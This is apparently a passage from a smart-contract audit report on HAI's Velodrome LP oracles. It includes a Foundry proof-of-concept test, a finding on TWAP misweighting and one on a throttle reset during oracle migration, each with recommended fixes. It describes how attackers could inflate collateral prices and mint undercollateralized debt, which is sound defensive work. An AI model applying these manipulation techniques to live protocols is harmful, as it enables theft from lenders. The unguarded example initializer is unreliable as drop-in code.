When a single-feed volatile pool moves down by more than the 20% cap, consider invalidating the pessimistic pricing path rather than reverting and preserving the previous higher cached low. One approach is to clear the stored daily low or mark it invalid when `_validateSingleFeedDailyLowDecrease()` detects an excessive decrease, which will cause `_getAdjustedPrice()` to revert with `NoValidPriceUpdates` until a fresh valid window is rebuilt. This maintains fail-closed behavior without locking in an overstated collateral value.

```solidity
function _validateSingleFeedDailyLowDecrease(uint256 _currentPrice, uint256 _day, uint256 _todaysLow) internal {
  if (stable || !_isSingleFeed()) return;

  uint256 referencePrice;
  if (_todaysLow > 0) {
    referencePrice = _todaysLow;
  } else if (_day > 0 && _hasValidDailyLow(_day - 1)) {
    referencePrice = dailyLow[_day - 1];
  }

  if (referencePrice == 0) return;

  uint256 minimumPrice =
    FixedPointMathLib.mulDivDownFullPrecision(referencePrice, BPS - MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS, BPS);
  if (_currentPrice < minimumPrice) {
    // Clear current day's cached low to invalidate pessimistic reads
    // until a fresh valid window is established
    dailyLow[_day] = 0;
    revert SingleFeedDailyLowDecreaseTooLarge();
  }
}
```

If desired, also gate first-of-day upward resets by validating that any new daily low is not materially above the last accepted reference, preventing the cache from being refreshed from a stale higher value after a gap in updates. This reduces the risk of the guard locking in an elevated reference point that later blocks legitimate corrections.

### Proof-of-Concept
<details>
<summary>`test/poc/SingleFeedCrashGuardPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {MockChainlinkFeed, MockVeloPool, PoCBase} from './PoC.t.sol';

contract SingleFeedCrashGuardPoC is PoCBase {
  function test_singleFeedCrashGuardPinsPessimisticPriceAboveMarket() public {
    _mockSequencerUp();

    address keeper = makeAddr('keeper');

    MockVeloPool pool = _newMockPool(USDC, VELO, false, 1e6, 1e18);
    MockChainlinkFeed usdcFeed = _newFeed(200_000_000);
    PessimisticVeloSingleOracle oracle = _deployOracle(address(pool), address(usdcFeed), address(0), POINTS);

    oracle.setOperator(keeper, true);

    // Honest keeper records a healthy daily low while the pool still implies a 1:1 token ratio.
    pool.setConstantObservations(1_000_000, 1e18, POINTS + 1);
    vm.prank(keeper);
    oracle.updatePrice();

    uint256 day = oracle.currentDay();
    uint256 cachedHigh = oracle.getCurrentPoolPrice(true);
    assertEq(cachedHigh, 400_000_000);
    assertEq(oracle.dailyLow(day), cachedHigh);

    // The unfed side then sells off sharply. Live pricing falls by >20%, but the new guard
    // blocks the keeper from recording that lower market price.
    // Model a sharp unfed-side selloff using a constant-product-consistent reserve move:
    // reserve0 falls by 21% while reserve1 rises proportionally.
    pool.setConstantObservations(790_000, 1_265_822_784_810_126_582, POINTS + 1);

    uint256 livePrice = oracle.getCurrentPoolPrice(false);
    assertLt(livePrice, 320_000_000);

    vm.prank(keeper);
    vm.expectRevert(PessimisticVeloSingleOracle.SingleFeedDailyLowDecreaseTooLarge.selector);
    oracle.updatePrice();

    uint256 pinnedPrice = oracle.getCurrentPoolPrice(true);
    uint256 overvaluationBps = ((pinnedPrice - livePrice) * 10_000) / livePrice;

    assertEq(oracle.dailyUpdates(day), 1);
    assertEq(oracle.dailyLow(day), cachedHigh);
    assertEq(pinnedPrice, cachedHigh);
    assertGt(pinnedPrice, livePrice);
    assertGt(overvaluationBps, 2_500);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/PoC.t.sol -vvv`

**Impact:**

The PoC passes and shows that after an initial healthy update records a daily low of 400,000,000, a later sharp market drop causes the live oracle price to fall below the 20% guard threshold, but `updatePrice()` reverts with `SingleFeedDailyLowDecreaseTooLarge`. As a result, `getCurrentPoolPrice(true)` remains pinned to the older higher cached value instead of updating downward, demonstrating an overstated "pessimistic" collateral price above current market.

<a id="l-22-single-feed-velodrome-twap-pricing-misweights-variable-observation-intervals"></a>

## <span style="color:#3b82f6; font-weight:700;">L-22</span> Single-feed Velodrome TWAP pricing misweights variable observation intervals

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

This finding was identified in the upstream commit 659c73fb in review [4b825020](/scans/4b825020-b9ec-484f-adfd-6e74ea4a11af?finding=391860f7-436b-4f42-abe9-e2276d57ca70)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The oracle averages Velodrome observations by count rather than by duration, allowing short manipulated intervals to receive the same weight as longer honest intervals when observation gaps vary. This can inflate single-feed LP collateral prices, potentially enabling users to borrow against overstated values and leave undercollateralized debt when a lower honest price is recorded.

### Description
`PessimisticVeloSingleOracle` derives missing token prices and single-feed LP caps from Velodrome's stored observations. The contract treats each sampled interval as an equal vote, dividing accumulated values by `points` instead of by total elapsed time. While `_getAverageReserves()` at `PessimisticVeloSingleOracle.sol:856-870` computes per-interval reserve averages using the interval's real `timeElapsed`, callers discard that duration information when aggregating results.

In `getTwapPrice()` at lines 400-413, the function sums marginal prices across intervals but divides by `points` rather than weighting each price by its interval duration. Similarly, `_getTwapDerivedTokenPrice()` at lines 785-823 accumulates boosted derived prices and divides by `(points * 1e18)`, treating all sampled intervals equally. The reserve-averaging path at `_getTwapAverageReserves()` (lines 600-649) sums per-interval means and divides by `points`, again ignoring the fact that each interval may span a different duration.

This equal-weighting approach is sound only when every interval is exactly the same length. However, the constructor accepts `maxTwapObservationInterval` values above Velodrome's base 30-minute cadence, and `_getTwapStartIndex()` (lines 837-854) validates only that the latest observation is fresh and no individual interval exceeds the maximum, not that all intervals are uniform. Once unequal gaps are valid, the arithmetic is no longer a true time-weighted average.

An actor who can influence pool reserves and the timing of pool interactions can force observations at the minimum 30-minute cadence while the pool sits in a favorable reserve regime, then allow unfavorable periods to occupy fewer but longer intervals. When the operator calls `updatePrice()`, the biased averages flow through `getTokenPrices()` for missing-token price derivation and `_capSingleFeedPrice()` for single-feed LP cap calculation, both of which feed `_getFairReservesPricing()` and ultimately the daily pessimistic low cached by `updatePrice()`. If users mint against the inflated cached price before a lower update is recorded, the system can hold undercollateralized debt.

### Impact Explanation
Single-feed Velodrome LP or vault collateral prices can be inflated relative to a true duration-weighted average. When the oracle backs collateral valuation, borrowers can exploit the overstated price to mint against inflated values. The system is left with undercollateralized debt or distorted liquidation pricing once an honest update records a lower value, particularly when the pessimistic daily-low mechanism returns an artificially high minimum because the attacker has kept all recorded lows in the active window elevated.

### Likelihood Explanation
Exploitation requires a single-feed deployment with `maxTwapObservationInterval` configured above 30 minutes, the ability to influence both pool reserves and observation timing across multiple intervals, and the opportunity to benefit before the operator-gated `updatePrice()` records a lower pessimistic price. These are realistic but material constraints that reduce the overall likelihood.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:400-413](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L400-L413)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    (uint256 i, uint256 length) = _getTwapStartIndex(poolContract);

    for (; i < length;) {
      (uint256 reserve0Average, uint256 reserve1Average) = _getAverageReserves(poolContract, i);
      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }
```
</details>

  - `getTwapPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:419-449](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L419-L449)

</summary>

```solidity
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // derive token1's price by averaging each sampled token1/token0 price
        price1 = _getTwapDerivedTokenPrice(token0, price0);
        if (price1 == 0) {
          revert InvalidDerivedPrice();
        }
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // derive token0's price by averaging each sampled token0/token1 price
      price0 = _getTwapDerivedTokenPrice(token1, price1);
      if (price0 == 0) {
        revert InvalidDerivedPrice();
      }
    }
  }

  /* ========== MUTATIVE FUNCTIONS ========== */

  /// @notice Checks current token price and saves the price if it is the day's lowest.
  /// @dev This may only be called by approved addresses; the more frequently it is called the better.
  // @param _pool LP token to update pricing for.
  function updatePrice() external {
    // don't let just anyone update deez prices
    if (!operator[msg.sender]) {
      revert NotOperator();
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:600-649](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L600-L649)

</summary>

```solidity
  function _capSingleFeedPrice(
    uint256 _lpPrice,
    uint256 _totalSupply,
    uint256 _price0,
    uint256 _price1
  ) internal view returns (uint256 cappedPrice) {
    cappedPrice = _lpPrice;
    if (!_isSingleFeed()) return cappedPrice;

    // Bound the LP price by twice the value of the trusted (fed) side. Both the trusted-side bound and the fair
    // value it is compared against are computed from the same TWAP-averaged reserves and the same totalSupply,
    // so a single-block reserve OR totalSupply change (e.g. a flash mint/burn that would otherwise mismatch
    // TWAP reserves with spot supply) cannot move the bound -- the supply cancels in the ratio below. The spot
    // fair price is then scaled by that supply-independent fraction, which still tracks a sustained drain of
    // the trusted reserve (the unfed-token depeg case) while staying invariant to liquidity-supply manipulation.
    (uint256 reserve0Average, uint256 reserve1Average) = _getTwapAverageReserves();

    uint256 trustedValue;
    if (token0Feed != address(0)) {
      trustedValue = 2 * FixedPointMathLib.mulDivDownFullPrecision(reserve0Average, _price0, _totalSupply);
    } else {
      trustedValue = 2 * FixedPointMathLib.mulDivDownFullPrecision(reserve1Average, _price1, _totalSupply);
    }

    uint256 fairValueTwap = _fairReservesValue(_totalSupply, _price0, _price1, reserve0Average, reserve1Average);
    if (fairValueTwap == 0 || trustedValue >= fairValueTwap) return cappedPrice;

    cappedPrice = FixedPointMathLib.mulDivDownFullPrecision(_lpPrice, trustedValue, fairValueTwap);
  }

  // average of the per-interval TWAP reserves over the configured window, normalized to 18 decimals
  function _getTwapAverageReserves() internal view returns (uint256 reserve0Average, uint256 reserve1Average) {
    IVeloPool poolContract = IVeloPool(pool);
    (uint256 i, uint256 length) = _getTwapStartIndex(poolContract);

    uint256 reserve0Sum;
    uint256 reserve1Sum;
    for (; i < length;) {
      (uint256 reserve0Interval, uint256 reserve1Interval) = _getAverageReserves(poolContract, i);
      reserve0Sum += reserve0Interval;
      reserve1Sum += reserve1Interval;

      unchecked {
        i++;
      }
    }

    reserve0Average = _normalizeReserve(reserve0Sum / points, decimals0);
    reserve1Average = _normalizeReserve(reserve1Sum / points, decimals1);
  }
```
</details>

  - `_capSingleFeedPrice()`
  - `_getTwapAverageReserves()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:785-823](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L785-L823)

</summary>

```solidity
  function _getTwapDerivedTokenPrice(
    address _knownToken,
    uint256 _knownTokenPrice
  ) internal view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);
    bool knownTokenIsToken0 = _knownToken == token0;

    (uint256 i, uint256 length) = _getTwapStartIndex(poolContract);

    for (; i < length;) {
      (uint256 reserve0Average, uint256 reserve1Average) = _getAverageReserves(poolContract, i);
      (uint256 knownReserve, uint256 derivedReserve) =
        _getNormalizedReservePair(knownTokenIsToken0, reserve0Average, reserve1Average);
      if (knownReserve == 0 || derivedReserve == 0) {
        revert InvalidDerivedPrice();
      }

      // Accumulate each sample at 1e18-boosted precision and floor only once (below), instead of flooring every
      // sample to 8 decimals before summing. Round-then-average could floor sub-unit-but-nonzero sample prices
      // to zero and drag a valid average down to zero, reverting the update (L-19). The 1e18 boost is safe: a
      // mulDivDownFullPrecision uses 512-bit intermediates and an 8-decimal Chainlink price leaves ample headroom.
      if (stable) {
        (uint256 knownDerivative, uint256 derivedDerivative) =
          _getScaledStableDerivativePair(knownReserve, derivedReserve);
        if (knownDerivative == 0 || derivedDerivative == 0) {
          revert InvalidDerivedPrice();
        }
        twapPrice +=
          FixedPointMathLib.mulDivDownFullPrecision(_knownTokenPrice * 1e18, knownDerivative, derivedDerivative);
      } else {
        twapPrice += FixedPointMathLib.mulDivDownFullPrecision(_knownTokenPrice * 1e18, knownReserve, derivedReserve);
      }

      unchecked {
        i++;
      }
    }

    twapPrice /= (points * 1e18);
```
</details>

  - `_getTwapDerivedTokenPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:837-870](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L837-L870)

</summary>

```solidity
  function _getTwapStartIndex(IVeloPool _poolContract) internal view returns (uint256 startIndex, uint256 length) {
    length = _poolContract.observationLength() - 1;
    startIndex = length - points;

    IVeloPool.Observation memory latestObservation = _poolContract.observations(length);
    if (block.timestamp - latestObservation.timestamp > maxTwapObservationInterval) {
      revert TwapObservationTooOld();
    }

    // Reject any window whose earliest sampled observation predates the latest sequencer recovery. During an
    // outage no observations are written, so the first interval after a restart would span the gap and average
    // frozen pre-outage reserves into the derived price. Observation timestamps are monotonic, so a start
    // observation at/after recovery guarantees no sampled interval straddles recovery (per-interval validation
    // is redundant). Fail closed until enough post-recovery observations exist (~points * 30 min after restart).
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (_poolContract.observations(startIndex).timestamp < sequencerStartedAt) {
      revert TwapObservationNotPostRecovery();
    }
  }

  function _getAverageReserves(
    IVeloPool _poolContract,
    uint256 _index
  ) internal view returns (uint256 reserve0Average, uint256 reserve1Average) {
    IVeloPool.Observation memory nextObservation = _poolContract.observations(_index + 1);
    IVeloPool.Observation memory currentObservation = _poolContract.observations(_index);
    uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
    if (timeElapsed > maxTwapObservationInterval) {
      revert TwapObservationIntervalTooLong();
    }

    reserve0Average = (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
    reserve1Average = (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;
  }
```
</details>

  - `_getTwapStartIndex()`
  - `_getAverageReserves()`

### Recommendation
Make every TWAP-derived path duration-weighted by accumulating `intervalValue * timeElapsed` and dividing by the sum of all sampled `timeElapsed` values. For reserve averaging, sum cumulative reserve deltas across the full window and divide by total elapsed time instead of averaging per-interval means. This removes the cadence-dependent bias without weakening liveness checks.

For `getTwapPrice()` and `_getTwapDerivedTokenPrice()`, track the total duration alongside the sum:

```solidity
uint256 totalTime;
for (; i < length;) {
  (uint256 reserve0Average, uint256 reserve1Average) = _getAverageReserves(poolContract, i);
  uint256 timeElapsed = poolContract.observations(i + 1).timestamp - poolContract.observations(i).timestamp;
  twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average) * timeElapsed;
  totalTime += timeElapsed;
  unchecked { i++; }
}
twapPrice /= totalTime;
```

For `_getTwapAverageReserves()`, replace the per-interval mean approach with a direct cumulative calculation:

```solidity
IVeloPool.Observation memory earliest = poolContract.observations(startIndex);
IVeloPool.Observation memory latest = poolContract.observations(length);
uint256 totalTime = latest.timestamp - earliest.timestamp;
reserve0Average = _normalizeReserve(
  (latest.reserve0Cumulative - earliest.reserve0Cumulative) / totalTime, 
  decimals0
);
reserve1Average = _normalizeReserve(
  (latest.reserve1Cumulative - earliest.reserve1Cumulative) / totalTime, 
  decimals1
);
```

If matching Velodrome's fixed-cadence behavior is a hard requirement, also enforce `maxTwapObservationInterval == VELO_OBSERVATION_PERIOD` so unequal intervals are rejected rather than silently misweighted.

<a id="l-23-oracle-migration-resets-velo-vault-pps-throttle-state-and-allows-an-immediate-one-step-price-jump"></a>

## <span style="color:#3b82f6; font-weight:700;">L-23</span> Oracle migration resets Velo vault PPS throttle state and allows an immediate one-step price jump

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

This finding was identified in the upstream commit 659c73fb in review [4b825020](/scans/4b825020-b9ec-484f-adfd-6e74ea4a11af?finding=bc460e64-01c7-4dce-a34b-3a3047d2cc86)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When governance replaces an existing Beefy or Yearn Velo vault relayer with a fresh instance, the new relayer initializes its `acceptedPricePerFullShare` directly from the live vault price per share without inheriting the retired relayer's throttled state. This allows a higher live PPS to become immediately usable for collateral pricing once the migration completes, bypassing the intended 1%-per-hour growth throttle and potentially permitting borrowers to mint excess debt or avoid liquidation against an overstated collateral value.

### Description
`AbstractVeloVaultRelayer` enforces a 1%-per-hour upward cap on vault price per share changes to smooth collateral pricing. During normal operation, `_updatePricePerFullShare()` only accepts a new PPS if sufficient time has elapsed and the increase is within the cap. However, when a new `BeefyVeloVaultRelayer` or `YearnVeloVaultRelayer` is deployed, its constructor calls `_initializePricePerFullShare()`, which sets both `acceptedPricePerFullShare` and `lastPricePerFullShareUpdateTime` directly from the live vault's `getPricePerFullShare()` or `pricePerShare()` without referencing the retired relayer's cached state.

Because governance controls oracle migration through `OracleRelayer`, the replacement flow typically involves deploying a new relayer, wrapping it in a fresh `DelayedOracle`, and updating the collateral's oracle parameter. The `DelayedOracle` constructor copies the source result into both `_currentFeed` and `_nextFeed`, making the bootstrap value immediately readable through `getResultWithValidity()`. Once `OracleRelayer.updateCollateralPrice()` is invoked, it reads the delayed oracle's `_currentFeed` and pushes the new price into `SAFEEngine` in a single step.

If the live vault PPS is above the old relayer's accepted PPS at migration time, the new relayer accepts that full value without applying the old throttle history. The delayed oracle then snapshots that already-elevated PPS, and the next collateral price update delivers it to `SAFEEngine` immediately. This reset effectively discards the smoothing protection that the 1%-per-hour cap was designed to provide during oracle transitions.

### Impact Explanation
Borrowers holding the migrated collateral type can temporarily mint more debt or avoid liquidation against a higher collateral price than the retired relayer's throttle would have permitted. If the elevated PPS later reverses or would not have been reached under the intended ramp schedule, positions that appeared adequately collateralized at the migration price can become undercollateralized, leaving the protocol with bad debt and liquidation losses.

### Likelihood Explanation
The issue only arises during permissioned oracle migration events and requires the live vault PPS to exceed the old relayer's accepted PPS by a material amount at deployment time. An attacker must also hold or acquire a collateral position quickly enough to profit before pricing normalizes, making the combination uncommon.

### Affected Code
<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:119-128](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L119-L128)

</summary>

```solidity
  function _initializePricePerFullShare() internal {
    uint256 _pricePerFullShare = _getPricePerFullShare();
    if (_pricePerFullShare == 0) {
      revert AbstractVeloVaultRelayer_InvalidPricePerFullShare();
    }

    acceptedPricePerFullShare = _pricePerFullShare;
    lastPricePerFullShareUpdateTime = block.timestamp;

    emit UpdatePricePerFullShare(_pricePerFullShare);
```
</details>

  - `_initializePricePerFullShare()`

<details>
<summary>

[src/contracts/oracles/BeefyVeloVaultRelayer.sol:36-46](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/BeefyVeloVaultRelayer.sol#L36-L46)

</summary>

```solidity
  constructor(
    IBeefyVaultV7 _beefyVault,
    IVeloPool _veloPool,
    IPessimisticVeloLpOracle _veloLpOracle
  ) AbstractVeloVaultRelayer(_veloPool, _veloLpOracle, string(abi.encodePacked(_beefyVault.symbol(), ' / USD'))) {
    if (address(_beefyVault) == address(0)) {
      revert BeefyVeloVaultRelayer_NullBeefyVault();
    }

    beefyVault = _beefyVault;
    _initializePricePerFullShare();
```
</details>

  - Constructor

<details>
<summary>

[src/contracts/oracles/YearnVeloVaultRelayer.sol:36-46](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/YearnVeloVaultRelayer.sol#L36-L46)

</summary>

```solidity
  constructor(
    IYearnVault _yearnVault,
    IVeloPool _veloPool,
    IPessimisticVeloLpOracle _veloLpOracle
  ) AbstractVeloVaultRelayer(_veloPool, _veloLpOracle, string(abi.encodePacked(_yearnVault.symbol(), ' / USD'))) {
    if (address(_yearnVault) == address(0)) {
      revert YearnVeloVaultRelayer_NullYearnVault();
    }

    yearnVault = _yearnVault;
    _initializePricePerFullShare();
```
</details>

  - Constructor

<details>
<summary>

[src/contracts/oracles/DelayedOracle.sol:38-49](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/DelayedOracle.sol#L38-L49)

</summary>

```solidity
  constructor(IBaseOracle _priceSource, uint256 _updateDelay) {
    if (address(_priceSource) == address(0)) revert DelayedOracle_NullPriceSource();
    if (_updateDelay == 0) revert DelayedOracle_NullDelay();

    priceSource = _priceSource;
    updateDelay = _updateDelay;

    (uint256 _priceFeedValue, bool _hasValidValue) = _getPriceSourceResult();
    if (_hasValidValue) {
      _nextFeed = Feed(_priceFeedValue, _hasValidValue);
      _currentFeed = _nextFeed;
      lastUpdateTime = block.timestamp;
```
</details>

  - Constructor

<details>
<summary>

[src/contracts/OracleRelayer.sol:121-130](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/OracleRelayer.sol#L121-L130)

</summary>

```solidity
  function updateCollateralPrice(bytes32 _cType) external whenEnabled {
    (uint256 _priceFeedValue, bool _hasValidValue) = _cParams[_cType].oracle.getResultWithValidity();
    uint256 _updatedRedemptionPrice = _getRedemptionPrice();

    uint256 _safetyPrice =
      _hasValidValue ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].safetyCRatio) : 0;

    uint256 _liquidationPrice = _hasValidValue
      ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].liquidationCRatio)
      : 0;
```
</details>

  - `updateCollateralPrice()`

### Recommendation
Add a migration initializer for Beefy and Yearn Velo vault relayers that seeds `acceptedPricePerFullShare` and `lastPricePerFullShareUpdateTime` from the retired relayer's cached values instead of querying the live vault PPS. Use this path whenever replacing an oracle for an existing collateral type:

```solidity
function initializeFromPreviousRelayer(
    uint256 _previousAcceptedPPS,
    uint256 _previousUpdateTime
) external {
    if (acceptedPricePerFullShare != 0) revert AlreadyInitialized();
    acceptedPricePerFullShare = _previousAcceptedPPS;
    lastPricePerFullShareUpdateTime = _previousUpdateTime;
    emit UpdatePricePerFullShare(_previousAcceptedPPS);
}
```

If migration should preserve delayed-oracle staging semantics, avoid making the new `DelayedOracle` immediately valid from constructor-seeded data. Instead, expose a post-deploy initialization step that seeds `_nextFeed` from the new relayer but leaves `_currentFeed` empty until an explicit `updateResult()` call ages the source through the configured delay. This ensures the replacement oracle does not bypass its own staging period.